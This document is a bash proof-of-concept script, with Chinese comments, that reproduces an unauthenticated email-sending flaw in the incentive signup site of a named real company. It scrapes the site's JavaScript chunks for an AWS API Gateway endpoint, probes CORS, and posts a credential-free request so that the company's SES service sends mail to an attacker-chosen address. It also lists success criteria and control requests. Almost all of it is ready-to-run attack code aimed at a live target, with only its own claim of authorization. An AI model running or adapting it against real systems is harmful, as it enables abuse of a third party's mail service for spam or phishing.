#!/usr/bin/env bash
# cardcash 激励子站 signup → AWS API Gateway /dev/post-email-incentive 零凭据发信复现
# 用法：BAIT=<自控邮箱> bash cardcash_incentive_ses_unauth.sh
set -u
SITE="https://incentives.cardcash.com"
EP="https://dzb072qhfe.execute-api.us-east-1.amazonaws.com/dev/post-email-incentive"
BAIT="${BAIT:-probe-security-test@example.com}"

echo "=== 1) 取 sign-up 页引用的 Next.js chunk ==="
curl -s --noproxy '*' "$SITE/sign-up" \
  | grep -oE '/_next/static/chunks/pages/[^"]+\.js' | sort -u

echo "=== 2) 从 chunk 里抠 execute-api 端点 + 调用体结构 ==="
CHUNK="$SITE/_next/static/chunks/pages/sign-up-dc6f706ef1254832.js"
curl -s --noproxy '*' "$CHUNK" \
  | grep -oE 'https://[a-z0-9]+\.execute-api\.[a-z0-9-]+\.amazonaws\.com/[A-Za-z0-9/_-]+' | sort -u
curl -s --noproxy '*' "$CHUNK" \
  | grep -oE 'axios\.post\([^)]{0,400}' | head -5

echo "=== 3) CORS 预检（判是否有来源限制 / API Key）==="
curl -si --noproxy '*' -X OPTIONS "$EP" \
  -H "Origin: $SITE" \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type' \
  | grep -iE '^(HTTP/|access-control-|x-amzn-)'

echo "=== 4) 零凭据 POST（body 必须嵌套 data 一层）==="
curl -si --noproxy '*' -X POST "$EP" \
  -H 'Content-Type: application/json' \
  -H "Origin: $SITE" \
  --data-raw "{\"data\":{\"firstname\":\"SecTest\",\"lastname\":\"Probe\",\"company\":\"SecTest\",\"email\":\"$BAIT\",\"address\":\"1 Test St\",\"city\":\"Testville\",\"state\":\"FL\",\"zip\":\"33101\",\"description\":\"authorized security validation probe\"}}"

echo
echo "=== 判据 ==="
echo " 200 + [{\"ResponseMetadata\":{\"RequestId\":\"...\"},\"MessageId\":\"<ses-id>\"}] → SES 已受理，未授权发信成立"
echo " 502 InternalServerError → 多半是 body 结构/Content-Type 不对，不是鉴权拦截（改 {data:{...}} 再试）"
echo " 403 Missing Authentication Token → 该 stage 挂了 API Key/authorizer，此路不通，记录为负向"

echo "=== 5) 对照实验（可选，用于定性区分鉴权拦截 vs 解析异常）==="
# 非嵌套 body：预期 502 InternalServerErrorException
curl -s -o /dev/null -w 'flat-body   -> %{http_code}\n' --noproxy '*' -X POST "$EP" \
  -H 'Content-Type: application/json' \
  --data-raw "{\"firstname\":\"SecTest\",\"email\":\"$BAIT\"}"
# form-encoded：预期 502
curl -s -o /dev/null -w 'form-body   -> %{http_code}\n' --noproxy '*' -X POST "$EP" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "firstname=SecTest&email=$BAIT"